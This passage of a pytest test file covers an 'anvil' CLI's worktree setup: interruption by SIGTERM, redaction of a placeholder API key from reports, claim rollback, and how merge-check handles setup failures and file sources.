            f'sleep 30 & echo $! > "{pid_file}"; wait',
            "echo never>> setup.log",
        ]
        _append_config(project, yaml.safe_dump({"worktree_setup": {"commands": commands}}))
        process = subprocess.Popen(
            [sys.executable, "-m", "anvil.cli", "claim", "T001", "--worktree", "--json"],
            cwd=project,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        try:
            child = _child_pid(pid_file)  # the setup command is running
            process.send_signal(signal.SIGTERM)
            stdout, stderr = process.communicate(timeout=60)
        finally:
            process.kill()

        assert process.returncode == 143, stderr
        assert _stopped(child)  # nothing the command started is left behind
        # The report says the claim is held, and it is.
        data = json.loads(stdout)["data"]
        assert data["claim"]["task_id"] == "T001"
        assert _active_claim_tasks(project) == ["T001"]
        assert data["worktree_setup"]["failed"] == [
            {
                "command": commands[0],
                "status": "terminated",
                "exit_code": None,
                "output": "",
            }
        ]
        assert _reasons(data["worktree_setup"]) == {
            commands[1]: "not run: setup was interrupted"
        }
        (warning,) = data["warnings"]
        assert "(terminated)" in warning and "The claim is held" in warning
        assert "(the claim is already held)" in stderr

    @pytest.mark.skipif(os.name == "nt", reason="sends a POSIX signal")
    @pytest.mark.parametrize("as_json", [True, False])
    def test_sigterm_during_bundle_setup_reports_the_claim_then_exits_143(
        self, project: Path, tmp_path: Path, as_json: bool
    ) -> None:
        """A bundle claim ends the same way as a task claim: the coordinator
        claim is reported first, then the exit code says setup was cut short."""
        pid_file = tmp_path / "child.pid"
        command = f'sleep 30 & echo $! > "{pid_file}"; wait'
        _append_config(
            project, yaml.safe_dump({"worktree_setup": {"commands": [command]}})
        )
        created = runner.invoke(
            app, ["bundle", "create", "B001", "T001", "--prd", "default", "--json"]
        )
        assert created.exit_code == 0, created.output
        argv = ["claim", "B001", "--bundle", "--worktree", *(["--json"] if as_json else [])]
        process = subprocess.Popen(
            [sys.executable, "-m", "anvil.cli", *argv],
            cwd=project,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        try:
            child = _child_pid(pid_file)  # the setup command is running
            process.send_signal(signal.SIGTERM)
            stdout, stderr = process.communicate(timeout=60)
        finally:
            process.kill()

        assert process.returncode == 143, stderr
        assert _stopped(child)
        if as_json:
            (failure,) = json.loads(stdout)["data"]["worktree_setup"]["failed"]
            assert failure["status"] == "terminated"
        else:
            assert "Claimed bundle 'B001'" in stdout
            assert f"    FAILED:  {command} (terminated)" in stdout

    @pytest.mark.parametrize("as_json", [True, False])
    def test_secret_on_a_command_line_never_reaches_the_report(
        self, project: Path, as_json: bool
    ) -> None:
        secret = "supersecretvalue1234567890"
        command = f"echo API_KEY={secret} && exit 4"
        _append_config(project, yaml.safe_dump({"worktree_setup": {"commands": [command]}}))

        result = runner.invoke(
            app, ["claim", "T001", "--worktree", *(["--json"] if as_json else [])]
        )

        assert result.exit_code == 0, result.output
        # Not in the record, not in `warnings`, not in the stderr warning.
        assert secret not in result.output
        if not as_json:
            assert "Warning: worktree setup failed: `echo API_KEY=[REDACTED]" in result.stderr
            return
        data = json.loads(result.stdout)["data"]
        (failure,) = data["worktree_setup"]["failed"]
        assert failure["status"] == "exit 4"
        assert "[REDACTED]" in failure["command"] and "[REDACTED]" in failure["output"]
        assert "[REDACTED]" in data["warnings"][0]

    def test_rolled_back_claim_leaves_no_worktree_and_ran_no_setup(
        self, project: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        """A claim that fails after `git worktree add` is compensated exactly
        as before: setup only ever runs once the claim is durable."""
        import anvil.git_ops as git_ops
        from anvil.git_ops import ClaimPlanError

        marker = tmp_path / "setup-ran.log"
        _append_config(
            project,
            yaml.safe_dump(
                {
                    "worktree_setup": {
                        "copy": [".env"],
                        "link": ["node_modules"],
                        "commands": [f"echo ran>> {marker}"],
                    }
                }
            ),
        )
        calls: list[Path] = []
        real_setup = setup_mod.apply_worktree_setup

        def spy(config: Any, **kwargs: Any) -> Any:
            calls.append(kwargs["worktree"])
            return real_setup(config, **kwargs)

        monkeypatch.setattr(setup_mod, "apply_worktree_setup", spy)
        real_apply = git_ops.apply_claim_plan
        created: list[Path] = []

        def fail_after_worktree(plan: Any, *, cwd: Any = None, tracker: Any = None) -> Any:
            real_apply(plan, cwd=cwd, tracker=tracker)
            created.append(Path(plan.target_path))
            assert created[0].is_dir()  # the worktree really was created
            raise ClaimPlanError("injected_failure", "failure after worktree creation")

        monkeypatch.setattr(git_ops, "apply_claim_plan", fail_after_worktree)

        result = runner.invoke(app, ["claim", "T001", "--worktree", "--json"])

        assert result.exit_code == 1, result.output
        assert json.loads(result.stdout)["error"]["code"] == "injected_failure"
        assert calls == [] and not marker.exists()
        assert not created[0].exists()
        assert len(_git(project, "worktree", "list", "--porcelain").split("\n\n")) == 1
        assert _git(project, "branch", "--list", "agent/*") == ""
        assert _active_claim_tasks(project) == []

        # The same claim then succeeds and only now runs setup.
        monkeypatch.setattr(git_ops, "apply_claim_plan", real_apply)
        retry = runner.invoke(app, ["claim", "T001", "--worktree", "--json"])
        assert retry.exit_code == 0, retry.output
        assert calls == created and marker.exists()


# ---------------------------------------------------------------------------
# `anvil merge-check --run-checks`
# ---------------------------------------------------------------------------

_CHECKS_PRD = """# Project: Setup Check Fixture

## Summary

Fixture project for worktree-setup merge-check tests.

## Goals

- Exercise worktree setup in the merged-tree verification path.

## Requirements

- R001: Verification commands run against a prepared merged tree.

## Features

### F001: Setup check fixture feature

**Requirements:** R001

## Tasks

### T001: Needs the untracked env file

**Feature:** F001

Task whose check only passes when .env exists in the merged tree.

**Acceptance criteria:**

- The env file is readable.

**Verification:**

- `git hash-object .env`

### T002: Needs nothing

**Feature:** F001

Task whose check always passes.

**Acceptance criteria:**

- echo runs.

**Verification:**

- `echo merged-ok`
"""

_MERGE_CHECK_KEYS = {
    "task_id",
    "branch",
    "base_ref",
    "remote_checked",
    "base_reason",
    "behind_count",
    "has_conflicts",
    "conflict_probe",
    "reason",
    "checks",
    "checks_error",
    "siblings",
    "ok",
}


@pytest.fixture
def planned_project(repo: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """An initialised project whose two tasks carry verification commands."""
    monkeypatch.chdir(repo)
    steps = [
        ["init", "--name", "Setup Check Project"],
        ["prd", "parse"],
        ["prd", "review"],
        ["prd", "review", "--approve"],
        ["plan"],
        ["review", "tasks"],
    ]
    for index, step in enumerate(steps):
        if index == 1:
            (repo / ".anvil" / "prd.md").write_text(_CHECKS_PRD, encoding="utf-8")
        result = runner.invoke(app, step)
        assert result.exit_code == 0, result.output
    return repo


def _throwaway_leftovers(project: Path) -> list[Path]:
    return list((project / ".anvil" / "tmp").glob("merge-check-*"))


@pytest.mark.slow
class TestMergeCheck:
    def test_setup_is_applied_before_the_checks(
        self, planned_project: Path, tmp_path: Path
    ) -> None:
        project = planned_project
        claimed = runner.invoke(app, ["claim", "T001", "--actor", "mc", "--json"])
        assert claimed.exit_code == 0, claimed.output
        assert "worktree_setup" not in json.loads(claimed.stdout)["data"]

        # Without the setting the merged tree has no .env and the check fails.
        bare = runner.invoke(app, ["merge-check", "T001", "--run-checks", "--json"])
        assert bare.exit_code == 1, bare.output
        assert set(json.loads(bare.stdout)["error"]) >= _MERGE_CHECK_KEYS
        assert "worktree_setup" not in json.loads(bare.stdout)["error"]

        _append_config(
            project,
            "worktree_setup:\n  copy: ['.env']\n  link: [node_modules]\n"
            "  commands: ['echo prepared>> setup.log']\n",
        )
        result = runner.invoke(app, ["merge-check", "T001", "--run-checks", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        assert data["checks"] == [
            {"command": "git hash-object .env", "exit_code": 0, "detail": None}
        ]
        setup = data["worktree_setup"]
        assert setup["copied"] == [".env"] and setup["failed"] == []
        assert setup["ran"] == ["echo prepared>> setup.log"]
        if _symlinks_available(tmp_path):
            assert setup["linked"] == ["node_modules"]
        # Cleanup removed the throwaway worktree, not what it linked to.
        assert _throwaway_leftovers(project) == []
        assert (project / "node_modules" / "item.txt").exists()
        assert (project / ".env").exists()

    def test_checkout_whose_git_directory_is_kept_apart_is_still_the_source(
        self, planned_project: Path, tmp_path: Path
    ) -> None:
        """Such a repository is known by its Git directory, which holds no
        files to copy: the sources are the checkout's, as for a claim."""
        project = planned_project
        _git(project, "init", "-q", "--separate-git-dir", str(tmp_path / "meta"))
        _append_config(project, "worktree_setup:\n  copy: ['.env']\n")
        claimed = runner.invoke(
            app, ["claim", "T001", "--worktree", "--actor", "mc", "--json"]
        )
        assert claimed.exit_code == 0, claimed.output
        assert json.loads(claimed.stdout)["data"]["worktree_setup"]["copied"] == [".env"]

        result = runner.invoke(app, ["merge-check", "T001", "--run-checks", "--json"])

        assert result.exit_code == 0, result.output
        setup = json.loads(result.stdout)["data"]["worktree_setup"]
        assert setup["copied"] == [".env"] and setup["skipped"] == []

    def test_setup_failure_is_visible_and_never_a_pass(
        self, planned_project: Path
    ) -> None:
        project = planned_project
        claimed = runner.invoke(app, ["claim", "T002", "--actor", "mc"])
        assert claimed.exit_code == 0, claimed.output
        _append_config(
            project,
            # The first command leaves an untracked, not-ignored file behind.
            "worktree_setup:\n  commands: ['echo junk>> leftover.txt', "
            "'echo broken && exit 7']\n",
        )

        result = runner.invoke(app, ["merge-check", "T002", "--run-checks", "--json"])

        assert result.exit_code == 1, result.output
        envelope = json.loads(result.stdout)
        assert envelope["ok"] is False
        error = envelope["error"]
        assert "worktree setup failed" in error["message"]
        assert error["ok"] is False
        assert error["checks"] == []  # the passing check never got to run
        assert error["checks_error"] == "worktree setup failed; checks skipped"
        (failure,) = error["worktree_setup"]["failed"]
        assert failure["status"] == "exit 7" and failure["output"] == "broken"
        # Cleanup still succeeds with the leftover file in the worktree.
        assert _throwaway_leftovers(project) == []
        assert len(_git(project, "worktree", "list", "--porcelain").split("\n\n")) == 1

        text = runner.invoke(app, ["merge-check", "T002", "--run-checks"])
        assert text.exit_code == 1, text.output
        assert "    FAILED:  echo broken && exit 7 (exit 7)" in text.stdout
        assert "  Checks:    worktree setup failed; checks skipped" in text.stdout
        assert "Result: SETUP FAILED" in text.stderr
        assert "Result: OK" not in text.output

    def test_run_from_a_claim_worktree_takes_sources_from_the_main_checkout(
        self, planned_project: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        """Sources are the main checkout's, not those of the claim worktree
        the command is run from, and its state directory is never one."""
        project = planned_project
        claimed = runner.invoke(
            app, ["claim", "T001", "--worktree", "--actor", "mc", "--json"]
        )
        assert claimed.exit_code == 0, claimed.output
        claim_worktree = Path(json.loads(claimed.stdout)["data"]["worktree"])
        assert not (claim_worktree / ".env").exists()  # the main checkout's only
        links = _symlinks_available(tmp_path)
        if links:
            (project / ".env.local").symlink_to(project / ".anvil" / "config.yaml")
        _append_config(project, "worktree_setup:\n  copy: ['.env', '.env.local']\n")
        monkeypatch.setenv("ANVIL_ROOT", str(project))
        monkeypatch.chdir(claim_worktree)

        result = runner.invoke(app, ["merge-check", "T001", "--run-checks", "--json"])

        assert result.exit_code == 0, result.output
        setup = json.loads(result.stdout)["data"]["worktree_setup"]
        assert setup["copied"] == [".env"]
        if links:
            assert "anvil state directory" in _reasons(setup)[".env.local"]

    def test_no_setting_leaves_merge_check_unchanged(
        self, planned_project: Path
    ) -> None:
        claimed = runner.invoke(app, ["claim", "T002", "--actor", "mc"])
        assert claimed.exit_code == 0, claimed.output

        result = runner.invoke(app, ["merge-check", "T002", "--run-checks", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        assert set(data) == _MERGE_CHECK_KEYS
        assert data["checks"] == [
            {"command": "echo merged-ok", "exit_code": 0, "detail": None}
        ]
        assert result.stderr == ""

        text = runner.invoke(app, ["merge-check", "T002", "--run-checks"])
        assert text.exit_code == 0, text.output
        assert "Worktree setup" not in text.output

        # Nor does it start reporting a config that fails to load for another
        # reason: merge-check never read the config before this setting.
        _append_config(planned_project, "git_ops_mode: bogus\n")
        broken = runner.invoke(app, ["merge-check", "T002", "--run-checks", "--json"])
        assert broken.exit_code == 0, broken.output
        assert json.loads(broken.stdout)["data"] == data
        assert broken.stderr == ""
